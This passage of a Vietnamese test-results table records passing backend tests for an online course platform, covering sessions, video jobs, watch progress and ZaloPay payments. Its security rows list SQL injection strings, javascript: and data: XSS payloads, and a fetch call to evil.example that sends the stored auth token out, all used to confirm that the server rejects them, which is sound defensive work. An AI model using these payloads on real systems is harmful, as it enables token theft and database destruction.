| SEC-16 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | reset-password với token [[0]] → 400, mật khẩu nạn nhân không đổi | ✅ Đạt | 11 |
| SEC-17 | Bảo mật | Token không phải chuỗi — MySQL so cột chuỗi với số nên [0] khớp token bất kỳ bắt đầu bằng chữ | logout với refreshToken không phải chuỗi không đăng xuất phiên của người khác | ✅ Đạt | 22 |
| SEC-18 | Bảo mật | SQL injection | đăng nhập với email ' OR '1'='1 → 401, bảng users còn nguyên | ✅ Đạt | 3 |
| SEC-19 | Bảo mật | SQL injection | đăng nhập với email admin@test.local' --  → 401, bảng users còn nguyên | ✅ Đạt | 3 |
| SEC-20 | Bảo mật | SQL injection | đăng nhập với email "; DROP TABLE users; -- → 401, bảng users còn nguyên | ✅ Đạt | 3 |
| SEC-21 | Bảo mật | SQL injection | tìm kiếm khóa học với chuỗi injection → 200, không lỗi máy chủ | ✅ Đạt | 5 |
| SEC-22 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên sửa bài học với "javascript:fetch('https://evil.example/?t='+localStorage.getItem('hoisted.auth'))" → 400, không lưu | ✅ Đạt | 5 |
| SEC-23 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên sửa bài học với "JaVaScRiPt:alert(1)" → 400, không lưu | ✅ Đạt | 3 |
| SEC-24 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên sửa bài học với "data:text/html,<script>alert(1)</script>" → 400, không lưu | ✅ Đạt | 5 |
| SEC-25 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên sửa bài học với "không-phải-url" → 400, không lưu | ✅ Đạt | 4 |
| SEC-26 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên sửa bài học với 42 → 400, không lưu | ✅ Đạt | 4 |
| SEC-27 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | giảng viên tạo bài học với link javascript: → 400 | ✅ Đạt | 4 |
| SEC-28 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | link https hợp lệ được lưu; chuỗi rỗng gỡ link | ✅ Đạt | 9 |
| SEC-29 | Bảo mật | Link tài liệu bài học — chỉ http(s) (chống stored XSS qua javascript:) | dòng cũ đã lưu link javascript: không bao giờ được trả cho học viên | ✅ Đạt | 8 |
| SEC-30 | Bảo mật | Xuất CSV — chống CSV/formula injection | họ tên bắt đầu bằng = + - @ được thêm dấu ' và nháy kép được nhân đôi | ✅ Đạt | 11 |
| SEC-31 | Bảo mật | Admin tạo khóa học | không tạo thẳng ở trạng thái Đã xuất bản / Chờ duyệt (khóa mới chưa có bài) hay trạng thái lạ | ✅ Đạt | 19 |
| SEC-32 | Bảo mật | Dữ liệu sai kiểu / quá dài → 400 có lời giải thích, không phải 500 | khóa học: tên quá dài, slug có dấu, cấp độ lạ, ảnh bìa javascript:, tên là object | ✅ Đạt | 36 |
| SEC-33 | Bảo mật | Dữ liệu sai kiểu / quá dài → 400 có lời giải thích, không phải 500 | hồ sơ: họ tên là object / quá dài, tên đăng nhập sai mẫu → 400 | ✅ Đạt | 23 |
| SEC-34 | Bảo mật | JWT secret khi chạy production | thiếu, quá ngắn hoặc còn giá trị mẫu "change-me" → dừng khởi động; secret đủ dài → chạy | ✅ Đạt | 17 |
| SEC-35 | Bảo mật | Chống brute-force đăng nhập | sai mật khẩu quá 3 lần → 429, kể cả khi sau đó nhập đúng | ✅ Đạt | 24 |
| SEC-36 | Bảo mật | Chống brute-force đăng nhập | đăng nhập đúng (nhiều lần liên tiếp, cùng giây) không bị tính và không lỗi | ✅ Đạt | 29 |
| SESSIONS-01 | sessions.test.js | Giới hạn 2 thiết bị | thiết bị thứ 3 đăng nhập → thiết bị cũ nhất mất quyền ngay (cả access lẫn refresh), 2 thiết bị mới vẫn dùng được | ✅ Đạt | 52 |
| SESSIONS-02 | sessions.test.js | Giới hạn 2 thiết bị | đăng xuất trên một thiết bị → access token của thiết bị đó hết hiệu lực ngay, thiết bị kia không bị ảnh hưởng | ✅ Đạt | 23 |
| SESSIONS-03 | sessions.test.js | Giới hạn 2 thiết bị | đổi mật khẩu → thiết bị khác bị đăng xuất ngay, thiết bị đang đổi vẫn dùng tiếp | ✅ Đạt | 418 |
| SESSIONS-04 | sessions.test.js | Giới hạn 2 thiết bị | đăng ký cũng tạo phiên có sid; người dùng mỗi tài khoản đếm riêng | ✅ Đạt | 250 |
| SESSIONS-05 | sessions.test.js | Giới hạn 2 thiết bị | MAX_DEVICES=0 → không giới hạn; MAX_DEVICES=1 → chỉ thiết bị mới nhất | ✅ Đạt | 41 |
| SESSIONS-06 | sessions.test.js | Giới hạn 2 thiết bị | token cũ không có sid (phát trước bản cập nhật) vẫn dùng được tới khi hết hạn | ✅ Đạt | 9 |
| TYPESCRIPT-EXERCISE-01 | typescript-exercise.test.js | Trình biên dịch TypeScript | code đúng kiểu → JS không còn chú thích kiểu | ✅ Đạt | 365 |
| TYPESCRIPT-EXERCISE-02 | typescript-exercise.test.js | Trình biên dịch TypeScript | lỗi kiểu có số dòng; console được phép, DOM / require thì không | ✅ Đạt | 12 |
| TYPESCRIPT-EXERCISE-03 | typescript-exercise.test.js | Soạn và chấm bài TypeScript | giảng viên lưu bài TypeScript; lời giải qua toàn bộ test | ✅ Đạt | 66 |
| TYPESCRIPT-EXERCISE-04 | typescript-exercise.test.js | Soạn và chấm bài TypeScript | ngôn ngữ không hợp lệ → 400 | ✅ Đạt | 4 |
| TYPESCRIPT-EXERCISE-05 | typescript-exercise.test.js | Soạn và chấm bài TypeScript | học viên nộp code sai kiểu → COMPILE_ERROR kèm dòng, không chạy test, vẫn lưu bài nộp | ✅ Đạt | 14 |
| TYPESCRIPT-EXERCISE-06 | typescript-exercise.test.js | Soạn và chấm bài TypeScript | học viên nộp code đúng → ACCEPTED (cả test ẩn) | ✅ Đạt | 22 |
| TYPESCRIPT-EXERCISE-07 | typescript-exercise.test.js | Soạn và chấm bài TypeScript | kiểu đúng nhưng logic sai → WRONG_ANSWER như bài JavaScript | ✅ Đạt | 11 |
| VIDEO-ACCESS-01 | video-access.test.js | Ghi nhật ký | lấy khóa giải mã HLS → 1 dòng (user, nguồn HLS, IP, trình duyệt); lấy lại trong 10 phút không ghi thêm | ✅ Đạt | 14 |
| VIDEO-ACCESS-02 | video-access.test.js | Ghi nhật ký | video chưa mã hóa HLS: học viên không nhận MP4 → không ghi; giảng viên nhận MP4 → ghi nguồn MP4 | ✅ Đạt | 20 |
| VIDEO-ACCESS-03 | video-access.test.js | Ghi nhật ký | bài không có video → không ghi; người chưa mua → bị chặn, không ghi | ✅ Đạt | 10 |
| VIDEO-ACCESS-04 | video-access.test.js | Admin tra cứu | lọc theo người (ID trên watermark): kèm email, tên bài, khóa; đếm số IP | ✅ Đạt | 10 |
| VIDEO-ACCESS-05 | video-access.test.js | Admin tra cứu | lọc theo bài + ngày: ai đã xem bài này hôm nay | ✅ Đạt | 10 |
| VIDEO-ACCESS-06 | video-access.test.js | Admin tra cứu | không có bộ lọc → 400; học viên / giảng viên không xem được nhật ký | ✅ Đạt | 7 |
| VIDEO-JOBS-01 | video-jobs.test.js | enqueue / claim | không tạo job trùng khi bài đã có job đang chờ | ✅ Đạt | 4 |
| VIDEO-JOBS-02 | video-jobs.test.js | enqueue / claim | hai worker nhận cùng lúc → mỗi job chỉ một worker nhận (SKIP LOCKED) | ✅ Đạt | 9 |
| VIDEO-JOBS-03 | video-jobs.test.js | enqueue / claim | job RUNNING mất heartbeat → được nhận lại; quá số lần thử → FAILED và bài báo lỗi | ✅ Đạt | 14 |
| VIDEO-JOBS-04 | video-jobs.test.js | runOnce | xử lý xong (bài READY) → DONE | ✅ Đạt | 7 |
| VIDEO-JOBS-05 | video-jobs.test.js | runOnce | bài FAILED hoặc hàm xử lý ném lỗi → job FAILED kèm lý do | ✅ Đạt | 10 |
| VIDEO-JOBS-06 | video-jobs.test.js | runOnce | drain xử lý tuần tự đến khi hết job | ✅ Đạt | 13 |
| VIDEO-JOBS-07 | video-jobs.test.js | hls.enqueue theo HLS_WORKER | external: API chỉ ghi job, không tự mã hóa | ✅ Đạt | 3 |
| VIDEO-JOBS-08 | video-jobs.test.js | hls.enqueue theo HLS_WORKER | HLS_AUTO=false (test): không ghi job | ✅ Đạt | 2 |
| WATCH-PROGRESS-01 | watch-progress.test.js | Đoạn đã xem — tính toán | gộp đoạn chồng nhau, cắt theo độ dài video, bỏ dữ liệu sai | ✅ Đạt | 1 |
| WATCH-PROGRESS-02 | watch-progress.test.js | Đoạn đã xem — tính toán | chỉ lấy phần chưa có và không vượt quá thời gian cho phép | ✅ Đạt | 0 |
| WATCH-PROGRESS-03 | watch-progress.test.js | Đoạn đã xem — tính toán | phần trăm làm tròn xuống, 79,x% chưa đủ | ✅ Đạt | 1 |
| WATCH-PROGRESS-04 | watch-progress.test.js | Đoạn đã xem — tính toán | độ dài video cộng từ playlist | ✅ Đạt | 0 |
| WATCH-PROGRESS-05 | watch-progress.test.js | Phải xem tối thiểu 80% video | chưa xem → không hoàn thành được, nêu rõ lý do | ✅ Đạt | 25 |
| WATCH-PROGRESS-06 | watch-progress.test.js | Phải xem tối thiểu 80% video | xem đủ 80% theo thời gian thật → hoàn thành; chi tiết bài trả đúng phần đã xem | ✅ Đạt | 46 |
| WATCH-PROGRESS-07 | watch-progress.test.js | Phải xem tối thiểu 80% video | tua tới cuối: chỉ đoạn đã phát được tính | ✅ Đạt | 14 |
| WATCH-PROGRESS-08 | watch-progress.test.js | Phải xem tối thiểu 80% video | xem lặp một đoạn không tăng phần trăm | ✅ Đạt | 74 |
| WATCH-PROGRESS-09 | watch-progress.test.js | Phải xem tối thiểu 80% video | báo khống cả video ngay lập tức, hoặc gửi dồn dập → không được tính | ✅ Đạt | 133 |
| WATCH-PROGRESS-10 | watch-progress.test.js | Phải xem tối thiểu 80% video | phần bị giữ lại được nhận ở lần báo sau khi đủ thời gian | ✅ Đạt | 40 |
| WATCH-PROGRESS-11 | watch-progress.test.js | Phải xem tối thiểu 80% video | nghỉ một ngày không được cộng dồn cả ngày | ✅ Đạt | 36 |
| WATCH-PROGRESS-12 | watch-progress.test.js | Phải xem tối thiểu 80% video | qua quiz nhưng chưa xem video → bài chưa hoàn thành; xem đủ rồi mới hoàn thành | ✅ Đạt | 87 |
| WATCH-PROGRESS-13 | watch-progress.test.js | Phải xem tối thiểu 80% video | video chưa phát được (đang mã hóa / lỗi / chưa biết độ dài) → không chặn học viên | ✅ Đạt | 51 |
| WATCH-PROGRESS-14 | watch-progress.test.js | Phải xem tối thiểu 80% video | bài đã hoàn thành từ trước vẫn giữ hoàn thành | ✅ Đạt | 25 |
| WATCH-PROGRESS-15 | watch-progress.test.js | Phải xem tối thiểu 80% video | người chưa ghi danh không báo được tiến độ | ✅ Đạt | 17 |
| WATCH-PROGRESS-16 | watch-progress.test.js | Phải xem tối thiểu 80% video | MIN_WATCH_PERCENT=0 → tắt quy tắc | ✅ Đạt | 14 |
| ZALOPAY-01 | zalopay.test.js | ZaloPay — app_trans_id | bắt đầu bằng yymmdd giờ VN, ≤ 40 ký tự, suy ngược được orderId | ✅ Đạt | 1 |
| ZALOPAY-02 | zalopay.test.js | POST /api/orders/:id/pay — tạo giao dịch ZaloPay | ký MAC bằng key1 đúng thứ tự trường, trả order_url, ghi payment_method = ZALOPAY | ✅ Đạt | 14 |
| ZALOPAY-03 | zalopay.test.js | POST /api/orders/:id/pay — tạo giao dịch ZaloPay | ZaloPay từ chối / không phản hồi → 502, đơn vẫn PENDING | ✅ Đạt | 17 |
| ZALOPAY-04 | zalopay.test.js | POST /api/orders/:id/pay — tạo giao dịch ZaloPay | đặt đơn không tạo sẵn giao dịch ZaloPay (FE mở cổng qua /pay) | ✅ Đạt | 10 |
| ZALOPAY-05 | zalopay.test.js | POST /api/orders/verify — học viên quay về từ ZaloPay | hỏi lại ZaloPay (query ký key1) — chỉ PAID khi ZaloPay xác nhận, không tin status=1 trên URL | ✅ Đạt | 17 |
| ZALOPAY-06 | zalopay.test.js | POST /api/orders/verify — học viên quay về từ ZaloPay | ZaloPay báo thất bại → FAILED cho lần trả này, đơn vẫn PENDING để trả lại | ✅ Đạt | 6 |
| ZALOPAY-07 | zalopay.test.js | POST /api/orders/verify — học viên quay về từ ZaloPay | redirect đã ký key2 báo hủy → FAILED ngay dù query còn "đang xử lý"; checksum sai / status=1 không đủ | ✅ Đạt | 14 |
| ZALOPAY-08 | zalopay.test.js | POST /api/orders/verify — học viên quay về từ ZaloPay | số tiền ZaloPay báo không khớp → 400; đơn của người khác → 403 | ✅ Đạt | 8 |
| ZALOPAY-09 | zalopay.test.js | POST /api/orders/verify — học viên quay về từ ZaloPay | ZaloPay đã cấu hình → dev_mock=1 không còn đánh dấu PAID được | ✅ Đạt | 5 |
| ZALOPAY-10 | zalopay.test.js | POST /api/orders/zalopay-callback (server-to-server) | MAC sai (không phải key2) → -1, đơn giữ nguyên | ✅ Đạt | 7 |
| ZALOPAY-11 | zalopay.test.js | POST /api/orders/zalopay-callback (server-to-server) | số tiền không khớp → -1 | ✅ Đạt | 4 |
| ZALOPAY-12 | zalopay.test.js | POST /api/orders/zalopay-callback (server-to-server) | hợp lệ, không cần đăng nhập → PAID + enrollment; ZaloPay gọi lại → 2 | ✅ Đạt | 13 |
